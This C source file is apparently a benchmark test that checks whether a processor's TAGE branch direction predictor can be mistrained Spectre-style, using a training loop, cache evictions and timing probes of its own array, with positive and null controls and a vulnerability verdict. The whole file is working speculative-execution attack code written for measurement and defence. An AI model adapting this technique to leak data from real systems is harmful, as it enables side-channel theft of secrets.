/**
 * spectre-tage: TAGE direction mistraining (Spectre-class).
 *
 * A victim conditional branch is trained strongly taken so the TAGE direction
 * predictor latches the taken bias; the branch is then executed with the
 * opposite architectural outcome (not-taken).  The trained TAGE direction
 * transiently mis-predicts taken and speculatively executes the leak gadget,
 * caching probe[0x42] even though the branch architecturally does not take.
 * The null arm runs the same not-taken branch without the taken training, so
 * the attack-minus-null difference isolates the mistraining effect.
 *
 * This is pure direction-predictor mistraining, not Spectre-BSE (Zhu & Biondi
 * 2025): BSE evicts a bias-free Branch Status Table entry to corrupt branch
 * history, which requires a BST / bias-free history filter the core does not
 * have (standard TAGE + GHR/PHR).  The cache evictions here only clean probe
 * scoring; they do not evict predictor state, so any leak comes from the
 * trained TAGE direction surviving to mis-speculate the opposite outcome.
 */
#include "bench.h"

#ifndef SECURITY_ATTACK_ROUNDS
#define SECURITY_ATTACK_ROUNDS 80
#endif

static uint8_t probe_array[SC_PROBE_ENTRIES * SC_PROBE_STRIDE]
    __attribute__((aligned(SC_PAGE_BYTES)));

/* Victim conditional branch: if (flag) leak probe[0x42].  Trained flag=1. */
static volatile int victim_flag;
__attribute__((noinline))
static void victim_branch(void) {
  if (victim_flag) {
    volatile uint8_t t = probe_array[(uintptr_t)0x42 * SC_PROBE_STRIDE];
    (void)t;
  }
}

int main(void) {
  if (sc_time_selfcheck("spectre-tage") != 0)
    return 1;
  sc_geom_t g;
  sc_calibrate(&g);
  if (sc_evict_selftest_core(&g) != 0) {
    printf("SCRESULT spectre-tage ERROR reason=evict\n");
    return 1;
  }
  for (int i = 0; i < SC_PROBE_ENTRIES; i++)
    probe_array[(uintptr_t)i * SC_PROBE_STRIDE] = 0;
  sc_fence();
  uint32_t R = SECURITY_ATTACK_ROUNDS;

  /* Positive control: architectural taken branch registers probe[0x42]. */
  sc_score_t pos;
  sc_score_reset(&pos);
  for (uint32_t r = 0; r < R; r++) {
    sc_evict_capacity(&g);
    sc_fence();
    victim_flag = 1;
    victim_branch();
    sc_fence();
    sc_probe_array_pos_l1(probe_array, &g, &pos, 0xb0b + r, 0x42);
    pos.rounds++;
  }
  int pos_ok = sc_pos_ok(&pos, 0x42, R);

  /* Mistraining attempt: train the victim strongly taken so TAGE latches the
   * taken bias, then run it with flag=0 (architecturally not-taken).  The
   * trained TAGE direction transiently mis-predicts taken and leaks probe[0x42]
   * even though the branch does not take.  The capacity evictions only clean
   * probe scoring; they leave the trained TAGE direction intact. */
  sc_score_t atk;
  sc_score_reset(&atk);
  for (uint32_t r = 0; r < R; r++) {
    sc_evict_capacity(&g);
    sc_fence();
    victim_flag = 1;
    for (int t = 0; t < 30; t++)
      victim_branch();          /* train TAGE taken */
    sc_evict_capacity(&g);      /* clean probe scoring, not predictor state */
    victim_flag = 0;            /* architecturally not-taken */
    victim_branch();            /* TAGE mis-speculates taken */
    sc_fence();
    sc_probe_array(probe_array, &g, &atk, 0x2222 + r);
    atk.rounds++;
  }
  sc_decision_t d = sc_decide(&atk, &pos, 0x42, pos_ok);
  /* True null: the same not-taken branch without the taken training, so the
   * attack-minus-null difference isolates TAGE direction mistraining rather
   * than architectural taken residue. */
  sc_score_t nul;
  sc_score_reset(&nul);
  for (uint32_t r = 0; r < R; r++) {
    sc_evict_capacity(&g);
    sc_fence();
    victim_flag = 0;
    victim_branch();
    sc_fence();
    sc_probe_array(probe_array, &g, &nul, 0x3333 + r);
    nul.rounds++;
  }
  d = sc_decide(&atk, &nul, 0x42, pos_ok);
  sc_result("spectre-tage", &d, pos_ok, 0x42, R, &g);
  printf("[spectre-tage] attack(flag=0)=%u/%u null=%u/%u pos=%d\n",
         (unsigned)atk.hits[0x42], (unsigned)R, (unsigned)nul.hits[0x42],
         (unsigned)R, pos_ok);
  if (d.verdict == SC_VULNERABLE)
    printf("[spectre-tage] VULNERABLE: TAGE direction mistraining mis-speculation\n");
  else if (!pos_ok)
    printf("[spectre-tage] INCONCLUSIVE: positive control failed\n");
  else
    printf("[spectre-tage] NOT VULNERABLE: trained TAGE direction does not "
           "mis-speculate the opposite outcome\n");
  return 0;
}